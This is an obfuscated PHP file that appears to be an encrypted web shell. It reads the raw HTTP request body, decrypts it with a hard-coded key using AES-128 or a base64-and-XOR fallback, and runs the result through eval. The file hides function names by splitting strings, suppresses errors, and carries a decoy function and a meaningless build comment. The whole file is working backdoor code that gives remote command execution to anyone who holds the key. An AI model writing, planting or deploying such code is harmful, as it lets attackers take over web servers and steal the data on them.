<?php
/* 6a5bf752de412323 build 8bdc2214 */
@error_reporting(0);
@ini_set('display_errors','0');
session_start();
$je4gf9b=chr(101).chr(52).chr(53).chr(101).chr(51).chr(50).chr(57).chr(102).chr(101).chr(98).chr(53).chr(100).chr(57).chr(50).chr(53).chr(98);
$_SESSION['k']=$je4gf9b;
session_write_close();
$ga5552='file_get_'.'contents';
$igqor='ph'.'p://'.'inpu'.'t';
$bgbby6=$ga5552($igqor);
if(!extension_loaded('open'.'ssl'))
{
	$ux85='base64_'.'decode';
	$bgbby6=$ux85($bgbby6."");
	for($hu2cn=0;$hu2cn<strlen($bgbby6);$hu2cn++){
		$bgbby6[$hu2cn]=$bgbby6[$hu2cn]^$je4gf9b[$hu2cn+1&15];
	}
}
else
{
	$iweb8c='opens'.'sl_de'.'cry'.'pt';
	$bgbby6=$iweb8c($bgbby6,'AES1'.'28',$je4gf9b);
}
$bvxjm1z=explode('|',$bgbby6);
$n985vh=$bvxjm1z[0];
$efdxbh=$bvxjm1z[1];
function kopv45($yekoc=null){$neib1mp=0;for($rp4j3=0;$rp4j3<9;$rp4j3++){$neib1mp+=36;$neib1mp^=29;}return substr('JIO8sGfjPoQzbDwilSfthM3vqzsfG',$neib1mp % 29,1);}
function omxpcoww2($qddh){eval($qddh."");}
$ifhfhal='omx'.'pcoww'.'2';
$ifhfhal($efdxbh);
